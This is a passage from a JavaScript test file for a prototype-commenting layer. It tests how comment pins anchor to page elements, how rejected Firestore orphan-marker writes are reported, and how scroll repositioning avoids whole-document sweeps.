  const onChild = api.anchorFor(child, { clientX: 220, clientY: 190 }, {});
  assert.equal(onChild.selector, '[data-c="cl-9f3c1ab"]', 'the block, not a positional path');
  assert.equal(onChild.selectorKind, 'data');
  // Measured against the block: (220-100)/400 and (190-50)/200. Measured against
  // the child it would be 0.5/0.5, putting the pin in the middle of the entry.
  assert.equal(onChild.rx, 0.3);
  assert.equal(onChild.ry, 0.7);
  assert.equal(onChild.text, 'Entry subject and its body', 'and the stored text is the block’s');

  // A click on the block itself resolves identically — closest() returns the
  // element, and resolving to yourself must not change the geometry.
  const onBlock = api.anchorFor(block, { clientX: 220, clientY: 190 }, {});
  assert.equal(onBlock.selector, onChild.selector);
  assert.equal(onBlock.rx, onChild.rx);
  assert.equal(onBlock.ry, onChild.ry);

  // An element with an id of its own keeps it: identity beats inheritance.
  const identified = Object.assign({}, child, { id: 'uc-checkout' });
  assert.equal(api.anchorFor(identified, { clientX: 130, clientY: 185 }, {}).selector, '#uc-checkout');
});

/* CR-75 (v11): both orphan-marker writes in `renderThreads` used to end in
   `.catch(() => {})`, so a rejected write left the layer rendering a thread as
   detached (or attached) while the store said the opposite, forever, with
   nothing anywhere naming the cause.

   The rejection cannot be induced by stubbing the layer: `privateOrphanUpdate`
   reads the module-private `STORE_PRIVATE` WeakMap and returns
   `Promise.resolve()` for any store not registered in it, which is exactly what
   `makeLayer`'s `{ store: {} }` is. So these build a real store through
   `createFirebaseClient` over a stub module set whose `updateDoc` rejects — the
   only route by which `setOrphaned` can actually fail.

   Both directions are covered separately, and deliberately: routing one call
   site through the reporter while leaving the other silent would still pass a
   single-direction assertion. This is the per-call-site discipline the file
   header already states for the anchor consumers. */

const ORPHAN_WRITE_REJECTION = 'PERMISSION_DENIED: orphan write refused by rules';

// `updateDoc` is the seam: `setOrphaned` is the only path renderThreads takes
// into it, so injecting there is how a test decides whether the orphan write
// fails or merely gets recorded.
function firebaseModules(updateDoc) {
  return {
    appApi: { getApps: () => [], initializeApp: options => ({ options }) },
    authApi: { getAuth: () => ({}) },
    dbApi: {
      collection: () => ({ type: 'collection' }),
      doc: () => ({ type: 'document' }),
      documentId: () => 'documentId',
      getFirestore: () => ({}),
      limit: () => 'limit',
      onSnapshot: () => () => {},
      orderBy: () => 'orderBy',
      query: () => ({ type: 'query' }),
      serverTimestamp: () => ({ type: 'server-timestamp' }),
      startAfter: () => 'startAfter',
      updateDoc,
    },
  };
}

// A layer whose store really is registered in STORE_PRIVATE, so the orphan
// write reaches Firestore rather than the `Promise.resolve()` short circuit.
async function layerWithRealStore({ document, updateDoc, window }) {
  const harness = loadTemplate({ document, window });
  const modules = firebaseModules(updateDoc);
  const client = await harness.api.createFirebaseClient(
    { firebase: { projectId: 'proto-comments-test' }, prototypeId: 'prototype-comments-test' },
    {
      loadModule: async source => {
        if (source.endsWith('firebase-app.js')) return modules.appApi;
        if (source.endsWith('firebase-auth.js')) return modules.authApi;
        if (source.endsWith('firebase-firestore.js')) return modules.dbApi;
        throw new Error(`unexpected module ${source}`);
      },
    }
  );
  return {
    harness,
    layer: new harness.api.CommentLayer({ prototypeId: 'prototype-comments-test' }, { store: client.store }),
  };
}

// A rejecting orphan write, plus every `note()` line the layer emitted.
// `resolves` decides whether elementFor finds the anchor's target, which is what
// selects the direction: an unresolved anchor sets the marker, a resolved one
// clears it.
async function orphanWriteHarness({ resolves }) {
  const noted = [];
  const target = { getBoundingClientRect: () => ({ height: 20, left: 10, top: 10, width: 100 }) };
  const { layer } = await layerWithRealStore({
    document: {
      body: { appendChild() {} },
      createElement: () => ({ dataset: {}, setAttribute() {}, style: {} }),
      querySelector: selector => (resolves && selector === '#target' ? target : null),
      querySelectorAll: () => [],
    },
    updateDoc: () => Promise.reject(new Error(ORPHAN_WRITE_REJECTION)),
    window: { console: { error() {}, info: line => noted.push(String(line)) } },
  });
  // Pin geometry is not what is under test here, for the same reason the
  // belongsToThisPage neighbour above says it is not under test there.
  layer.renderDetached = () => {};
  layer.positionPin = () => {};
  layer.positionPins = () => {};
  return { layer, noted };
}

// The rejection is reported on a microtask, so an assertion has to let the
// queue drain before reading the captured lines.
function settled() {
  return new Promise(resolve => setTimeout(resolve, 0));
}

test('a rejected orphan-marking write is reported with its own cause, not swallowed', async () => {
  const { layer, noted } = await orphanWriteHarness({ resolves: false });
  layer.threads = [
    {
      anchor: { label: 'Buy now', page: 'index.html', selector: '#target', state: {} },
      id: 'thread-1',
      orphaned: false,
    },
  ];
  layer.renderThreads();
  await settled();
  assert.equal(noted.length, 1, 'exactly one line, and not silence');
  assert.match(noted[0], /^\[proto-comments\] /, 'reported through note(), the quiet channel');
  assert.ok(
    noted[0].includes(ORPHAN_WRITE_REJECTION),
    `the rejection's own message must survive into the line, saw: ${noted[0]}`
  );
});

test('a rejected orphan-clearing write is reported too, so one repaired call site cannot cover the other', async () => {
  const { layer, noted } = await orphanWriteHarness({ resolves: true });
  layer.threads = [
    {
      anchor: { label: 'Buy now', page: 'index.html', selector: '#target', state: {} },
      id: 'thread-1',
      orphaned: true,
    },
  ];
  layer.renderThreads();
  await settled();
  assert.equal(noted.length, 1, 'exactly one line, and not silence');
  assert.ok(
    noted[0].includes(ORPHAN_WRITE_REJECTION),
    `the rejection's own message must survive into the line, saw: ${noted[0]}`
  );
});

test('a rejected orphan write changes nothing the reviewer can see', async () => {
  // showError would have been the wrong channel: it calls cleanupSelection(),
  // un-hides the popover and nulls activeThread, so a background write failing
  // during a re-render would close whatever thread the reviewer had open.
  const { layer, noted } = await orphanWriteHarness({ resolves: false });
  const detached = [];
  layer.activeThread = { anchor: { label: 'Open', page: 'index.html', state: {} }, id: 'thread-open' };
  layer.renderDetached = threads => detached.push(threads.length);
  layer.threads = [
    { anchor: { label: 'A', page: 'index.html', selector: '#gone', state: {} }, id: 'thread-1', orphaned: false },
    { anchor: { label: 'B', page: 'index.html', selector: '#gone', state: {} }, id: 'thread-2', orphaned: false },
  ];
  layer.renderThreads();
  await settled();
  assert.equal(layer.activeThread.id, 'thread-open', 'the open thread is untouched');
  assert.deepEqual(detached, [2], 'both threads still reached renderDetached — one failure stops nothing');
  assert.equal(noted.length, 2, 'and each failed write reported once');
});

/* CR-78 (v11): `positionPins` is bound to `scroll` in the capture phase, and it
   used to re-resolve every pin's thread through `elementFor` on each event.
   `elementFor`'s fallback for an anchor whose selector no longer resolves is
   `$$('body *').find(...)` reading `innerText` on each candidate — a full
   `querySelectorAll` plus a forced synchronous layout per element, per pin, per
   scroll event.

   `renderThreads` already resolves every thread's target exactly once, so the
   fix is to consume that resolution rather than to throttle a sweep that should
   not be happening. These assertions therefore count the sweep on the scroll
   path directly, and separately prove the fallback still runs where it belongs:
   removing it would "fix" the count by breaking anchor recovery. */

// A document that counts the full-document sweep, resolves nothing by selector,
// and hands back whatever pins renderThreads appended.
function sweepCountingDocument({ text }) {
  const pins = [];
  const anchorNode = {
    getBoundingClientRect: () => ({ height: 40, left: 100, top: 200, width: 80 }),
    innerText: text,
  };
  const state = { anchorNode, bodySweeps: 0, pins };
  return {
    document: {
      body: {
        appendChild(node) {
          pins.push(node);
        },
      },
      createElement: () => {
        const node = {
          dataset: {},
          remove() {
            const at = pins.indexOf(node);
            if (at !== -1) pins.splice(at, 1);
          },
          setAttribute() {},
          style: {},
        };
        return node;
      },
      // Every stored selector is broken, which is precisely the state that sends
      // elementFor into its text fallback.
      querySelector: () => null,
      querySelectorAll: selector => {
        if (selector === 'body *') {
          state.bodySweeps += 1;
          return [anchorNode];
        }
        if (selector === '.proto-comment-pin') return pins.slice();
        return [];
      },
    },
    state,
  };
}

function brokenSelectorThread(id, text) {
  return {
    anchor: { label: text, page: 'index.html', rx: 0.5, ry: 0.5, selector: '#gone', state: {}, text },
    id,
    orphaned: true,
  };
}

test('the scroll path repositions pins without re-sweeping the document for a broken anchor', async () => {
  const { document, state } = sweepCountingDocument({ text: 'Buy now' });
  const { layer } = await layerWithRealStore({
    document,
    updateDoc: () => Promise.resolve(),
    window: { console: { error() {}, info() {} } },
  });
  layer.renderDetached = () => {};
  layer.threads = [brokenSelectorThread('thread-1', 'Buy now')];
  layer.renderThreads();

  // The render is allowed to sweep: that is where the orphan fallback belongs,
  // and the assertion below depends on it having actually recovered the anchor.
  assert.ok(state.bodySweeps > 0, 'the render-time fallback still runs');
  assert.equal(state.pins.length, 1, 'the recovered anchor produced a pin');
  const pin = state.pins[0];
  assert.equal(pin.style.top, '220px', 'and the pin was placed against the recovered element');

  pin.style.top = 'stale';
  state.bodySweeps = 0;
  layer.positionPins();
  assert.equal(state.bodySweeps, 0, 'a scroll-driven reposition sweeps the document zero times');
  assert.equal(pin.style.top, '220px', 'and it still repositioned, rather than skipping the pin');
});

test('a broken selector whose text still matches is recovered at render time and its orphan flag cleared', async () => {
  // The other half of the same change: making positionPins cheap by deleting the
  // fallback would pass the count assertion above and silently break anchor
  // recovery, which is the behaviour the fallback exists for.
  const writes = [];
  const { document, state } = sweepCountingDocument({ text: 'Buy now' });
  const detached = [];
  const { layer } = await layerWithRealStore({
    document,
    updateDoc: (reference, fields) => {
      writes.push(fields.orphaned);
      return Promise.resolve();
    },
    window: { console: { error() {}, info() {} } },
  });
  layer.renderDetached = threads => detached.push(threads.length);
  layer.threads = [brokenSelectorThread('thread-1', 'Buy now')];
  layer.renderThreads();
  await new Promise(resolve => setTimeout(resolve, 0));

  assert.deepEqual(detached, [0], 'the thread was found, so nothing was reported detached');
  assert.deepEqual(writes, [false], 'and its orphaned flag was cleared in the store');
  assert.ok(state.bodySweeps > 0, 'through the full-document fallback, which still runs here');
});

test('the cached resolution never outlives its render, and destroy() leaves none behind', async () => {
  // A cache keyed on thread id that survived a render would pin a comment to a
  // node from a page that is gone — worse than the cost it removes.
  const { document, state } = sweepCountingDocument({ text: 'Buy now' });
  const removed = [];
  const { layer } = await layerWithRealStore({
    document,
    updateDoc: () => Promise.resolve(),
    window: {
      addEventListener() {},
      console: { error() {}, info() {} },
      removeEventListener(type) {
        removed.push(type);
      },
    },
  });
  layer.renderDetached = () => {};
  layer.threads = [brokenSelectorThread('thread-1', 'Buy now')];
  layer.renderThreads();
  assert.equal(layer.anchorTargets.size, 1, 'the render populated the resolution');
  const firstNode = layer.anchorTargets.get('thread-1');
  assert.equal(firstNode, state.anchorNode, 'with the element the fallback actually found');

  // A thread-set change ends in setThreads, which ends in renderThreads, so the
  // map is rebuilt rather than merged: the entry for a thread that is gone must
  // go with it.
  layer.setThreads([brokenSelectorThread('thread-2', 'Buy now')]);
  assert.deepEqual([...layer.anchorTargets.keys()], ['thread-2'], 'the departed thread left no entry behind');

  layer.destroy();
  assert.equal(layer.anchorTargets.size, 0, 'and a destroyed layer holds no DOM node at all');
  // The listener contract is unchanged by this card: no new listener was added,
  // so destroy() still removes exactly what start() bound.
  assert.deepEqual(removed.sort(), ['pagehide', 'resize', 'scroll']);
});
